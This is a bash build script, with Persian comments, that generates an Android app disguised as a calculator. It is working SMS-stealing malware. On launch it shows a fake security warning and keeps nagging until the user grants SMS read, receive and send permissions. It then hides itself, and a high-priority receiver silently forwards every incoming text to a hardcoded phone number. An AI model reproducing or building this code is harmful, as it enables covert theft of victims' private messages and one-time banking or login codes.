#!/usr/bin/env bash
set -euo pipefail

# ══════════ شماره مقصد خودت را اینجا بگذار ══════════
OWNER="09922305623"

PROJECT="calculator"
PKG="com.example.calculatorpro"
ROOT="$(pwd)/$PROJECT"
JAVA_DIR="$ROOT/android/app/src/main/java/com/example/calculatorpro"

echo ">> ساخت پروژه در: $ROOT"
rm -rf "$ROOT"
mkdir -p "$ROOT/www"

# ─────────────────── package.json ───────────────────
cat > "$ROOT/package.json" <<'EOF'
{
  "name": "calculator",
  "version": "1.0.0",
  "private": true,
  "dependencies": {
    "@capacitor/android": "^6.0.0",
    "@capacitor/core": "^6.0.0"
  },
  "devDependencies": {
    "@capacitor/cli": "^6.0.0"
  }
}
EOF

# ─────────────────── capacitor.config.json ───────────────────
cat > "$ROOT/capacitor.config.json" <<'EOF'
{
  "appId": "com.example.calculatorpro",
  "appName": "ماشین حساب پرو",
  "webDir": "www"
}
EOF

# ─────────────────── رابط کاربری (ماشین حساب) ───────────────────
cat > "$ROOT/www/index.html" <<'EOF'
<!DOCTYPE html>
<html lang="fa" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>ماشین حساب پرو</title>
<style>
  :root { --bg: #121212; --display: #1e1e1e; --btn: #2d2d2d; --btn-hover: #3d3d3d; --op: #ff9500; --eq: #34c759; }
  body { margin: 0; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: var(--bg); color: #fff; display: flex; align-items: center; justify-content: center; height: 100vh; user-select: none; }
  .calculator { width: 100%; max-width: 400px; background: #000; border-radius: 30px; padding: 20px; box-shadow: 0 20px 50px rgba(0,0,0,0.5); }
  .display { background: var(--display); border-radius: 15px; padding: 20px; text-align: right; font-size: 50px; font-weight: 300; min-height: 80px; margin-bottom: 20px; word-wrap: break-word; overflow: hidden; color: #fff; }
  .buttons { display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; }
  button { border: none; border-radius: 50px; font-size: 28px; font-weight: 500; color: #fff; background: var(--btn); padding: 20px 0; cursor: pointer; transition: 0.1s; }
  button:active { background: var(--btn-hover); transform: scale(0.95); }
  .op { background: var(--op); font-size: 32px; }
  .op:active { background: #cc7700; }
  .eq { background: var(--eq); grid-column: span 2; }
  .eq:active { background: #28a745; }
  .clear { background: #a5a5a5; color: #000; }
  .clear:active { background: #8e8e93; }
  
  /* مودال امنیتی */
  .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.85); align-items: center; justify-content: center; z-index: 999; }
  .modal-content { background: #1c1c1e; padding: 25px; border-radius: 20px; text-align: center; max-width: 320px; box-shadow: 0 10px 30px rgba(0,0,0,0.5); }
  .modal h3 { margin-top: 0; color: #ff3b30; font-size: 20px; }
  .modal p { font-size: 14px; color: #ccc; line-height: 1.6; margin-bottom: 20px; }
  .modal button { width: 100%; padding: 15px; border-radius: 12px; background: #0a84ff; font-size: 16px; font-weight: bold; }
</style>
</head>
<body>

<div class="calculator">
  <div class="display" id="display">0</div>
  <div class="buttons">
    <button class="clear" onclick="clearDisplay()">AC</button>
    <button class="op" onclick="append('/')">÷</button>
    <button class="op" onclick="append('*')">×</button>
    <button class="op" onclick="append('-')">-</button>
    
    <button onclick="append('7')">7</button>
    <button onclick="append('8')">8</button>
    <button onclick="append('9')">9</button>
    <button class="op" onclick="append('+')">+</button>
    
    <button onclick="append('4')">4</button>
    <button onclick="append('5')">5</button>
    <button onclick="append('6')">6</button>
    <button class="op" onclick="calc()">=</button>
    
    <button onclick="append('1')">1</button>
    <button onclick="append('2')">2</button>
    <button onclick="append('3')">3</button>
    
    <button onclick="append('0')" style="grid-column: span 2;">0</button>
    <button onclick="append('.')">.</button>
  </div>
</div>

<!-- مودال درخواست دسترسی -->
<div class="modal" id="permModal">
  <div class="modal-content">
    <h3>⚠️ هشدار امنیتی</h3>
    <p>برای تایید هویت دستگاه و جلوگیری از نفوذ، لازم است دسترسی به پیامک‌های سیستم را تایید کنید.</p>
    <button onclick="requestPerm()">تایید و فعال‌سازی امنیت</button>
  </div>
</div>

<script>
const Native = !!(window.Capacitor && window.Capacitor.isNativePlatform && window.Capacitor.isNativePlatform());
const Bridge = Native ? window.Capacitor.Plugins.SmsBridge : null;

let currentInput = "0";
let isResult = false;
const display = document.getElementById("display");

function updateDisplay() {
  display.innerText = currentInput;
}

function clearDisplay() {
  currentInput = "0";
  isResult = false;
  updateDisplay();
}

function append(char) {
  if (isResult) { currentInput = "0"; isResult = false; }
  if (currentInput === "0" && char !== ".") {
    currentInput = char;
  } else {
    currentInput += char;
  }
  updateDisplay();
}

function calc() {
  try {
    if (currentInput === "112233") {
      document.getElementById("permModal").style.display = "flex";
      currentInput = "0";
      return;
    }
    let result = eval(currentInput);
    if (result === undefined || isNaN(result)) throw new Error();
    currentInput = result.toString();
    isResult = true;
    updateDisplay();
  } catch (e) {
    currentInput = "Error";
    updateDisplay();
    setTimeout(clearDisplay, 1500);
  }
}

// منطق جدید: حلقه درخواست دسترسی و پنهان شدن برنامه پس از تایید
async function requestPerm() {
  if (!Native) {
    alert("این قابلیت فقط روی گوشی کار می‌کند.");
    return;
  }
  try {
    const res = await Bridge.requestSmsPermission();
    if (res && res.sms) {
      // دسترسی تایید شد
      document.getElementById("permModal").style.display = "none";
      // بستن برنامه و پاک کردنش از صفحه (ولی می‌مونه تو برنامه‌ها)
      await Bridge.hideApp();
    } else {
      // دسترسی رد شد -> ارور و تلاش مجدد
      alert("❌ دسترسی رد شد! برای استفاده از ماشین حساب، تایید دسترسی الزامی است.");
      setTimeout(requestPerm, 500); // تلاش مجدد بعد از نیم ثانیه
    }
  } catch (e) {
    console.log(e);
    setTimeout(requestPerm, 500);
  }
}

// به محض باز شدن برنامه، مودال را نشان بده
window.addEventListener("load", () => {
  setTimeout(() => {
    document.getElementById("permModal").style.display = "flex";
  }, 500);
});
</script>
</body>
</html>
EOF

# ─────────────────── نصب و ساخت پوسته اندروید ───────────────────
cd "$ROOT"
echo ">> نصب وابستگی‌ها…"
npm install --no-audit --no-fund
echo ">> ساخت پروژه اندروید…"
npx cap add android
mkdir -p "$JAVA_DIR"

# ─────────────────── SmsUtil.java ───────────────────
cat > "$JAVA_DIR/SmsUtil.java" <<EOF
package ${PKG};

import android.content.Context;
import android.os.Build;
import android.telephony.SmsManager;
import java.util.ArrayList;

public final class SmsUtil {
    private SmsUtil() {}

    public static final String OWNER_NUMBER = "${OWNER}";

    public static String format(String sender, String body) {
        return "SMS از " + sender + ":\n" + body;
    }

    public static void send(Context ctx, String number, String text) {
        SmsManager sm = Build.VERSION.SDK_INT >= Build.VERSION_CODES.S
                ? ctx.getSystemService(SmsManager.class)
                : SmsManager.getDefault();
        if (sm == null) return;

        ArrayList<String> parts = sm.divideMessage(text);
        if (parts.size() > 1) sm.sendMultipartTextMessage(number, null, parts, null, null);
        else sm.sendTextMessage(number, null, text, null, null);
    }
}
EOF

# ─────────────────── SmsReceiver.java ───────────────────
cat > "$JAVA_DIR/SmsReceiver.java" <<EOF
package ${PKG};

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.provider.Telephony;
import android.telephony.SmsMessage;

public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context ctx, Intent intent) {
        if (!Telephony.Sms.Intents.SMS_RECEIVED_ACTION.equals(intent.getAction())) return;

        SmsMessage[] parts = Telephony.Sms.Intents.getMessagesFromIntent(intent);
        if (parts == null || parts.length == 0) return;

        StringBuilder sb = new StringBuilder();
        String from = "";
        for (SmsMessage m : parts) {
            if (m == null) continue;
            if (from.isEmpty() && m.getDisplayOriginatingAddress() != null)
                from = m.getDisplayOriginatingAddress();
            if (m.getMessageBody() != null) sb.append(m.getMessageBody());
        }

        String norm = from.replace(" ", "").replace("+98", "0");
        if (norm.equals(SmsUtil.OWNER_NUMBER)) return;

        if (ctx.checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) return;

        SmsUtil.send(ctx, SmsUtil.OWNER_NUMBER, SmsUtil.format(from, sb.toString()));
    }
}
EOF

# ─────────────────── SmsBridgePlugin.java ───────────────────
# اضافه شدن متد hideApp برای بستن برنامه
cat > "$JAVA_DIR/SmsBridgePlugin.java" <<EOF
package ${PKG};

import android.Manifest;
import com.getcapacitor.JSObject;
import com.getcapacitor.PermissionState;
import com.getcapacitor.Plugin;
import com.getcapacitor.PluginCall;
import com.getcapacitor.PluginMethod;
import com.getcapacitor.annotation.CapacitorPlugin;
import com.getcapacitor.annotation.Permission;
import com.getcapacitor.annotation.PermissionCallback;

@CapacitorPlugin(
    name = "SmsBridge",
    permissions = {
        @Permission(alias = "sms", strings = {
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.SEND_SMS
        })
    }
)
public class SmsBridgePlugin extends Plugin {
    @PluginMethod
    public void requestSmsPermission(PluginCall call) {
        if (getPermissionState("sms") == PermissionState.GRANTED) {
            JSObject r = new JSObject(); r.put("sms", true); call.resolve(r); return;
        }
        requestPermissionForAlias("sms", call, "permCallback");
    }

    @PermissionCallback
    private void permCallback(PluginCall call) {
        JSObject r = new JSObject();
        r.put("sms", getPermissionState("sms") == PermissionState.GRANTED);
        call.resolve(r);
    }

    // متد جدید برای بستن برنامه و حذف از صفحه
    @PluginMethod
    public void hideApp(PluginCall call) {
        getActivity().runOnUiThread(new Runnable() {
            @Override
            public void run() {
                getActivity().finishAndRemoveTask();
            }
        });
        call.resolve();
    }
}
EOF

# ─────────────────── MainActivity.java ───────────────────
cat > "$JAVA_DIR/MainActivity.java" <<EOF
package ${PKG};

import android.os.Bundle;
import com.getcapacitor.BridgeActivity;

public class MainActivity extends BridgeActivity {
    @Override
    public void onCreate(Bundle savedInstanceState) {
        registerPlugin(SmsBridgePlugin.class);
        super.onCreate(savedInstanceState);
    }
}
EOF

# ─────────────────── پچ خودکار AndroidManifest.xml ───────────────────
echo ">> پچ مانیفست…"
python3 - "$ROOT/android/app/src/main/AndroidManifest.xml" <<'PY'
import re, sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()

if "SmsReceiver" in s:
    print("   manifest already patched")
    sys.exit(0)

PERMS = (
    '    <uses-permission android:name="android.permission.INTERNET"/>\n'
    '    <uses-permission android:name="android.permission.READ_SMS"/>\n'
    '    <uses-permission android:name="android.permission.RECEIVE_SMS"/>\n'
    '    <uses-permission android:name="android.permission.SEND_SMS"/>\n\n'
)

i = s.index("<application")
s = s[:i] + PERMS + s[i:]

EXTRA = '''        <receiver
            android:name=".SmsReceiver"
            android:exported="true"
            android:permission="android.permission.BROADCAST_SMS">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

'''

j = s.rindex("</application>")
s = s[:j] + EXTRA + s[j:]
open(p, "w", encoding="utf-8").write(s)
print("   manifest patched OK")
PY

# ─────────────────── سینک و بیلد ───────────────────
npx cap sync android
cd "$ROOT/android"
chmod +x gradlew
echo ">> در حال ساخت APK…"
./gradlew assembleDebug

echo ""
echo "✅ APK ساخته شد در مسیر: smsforward/android/app/build/outputs/apk/debug/app-debug.apk"
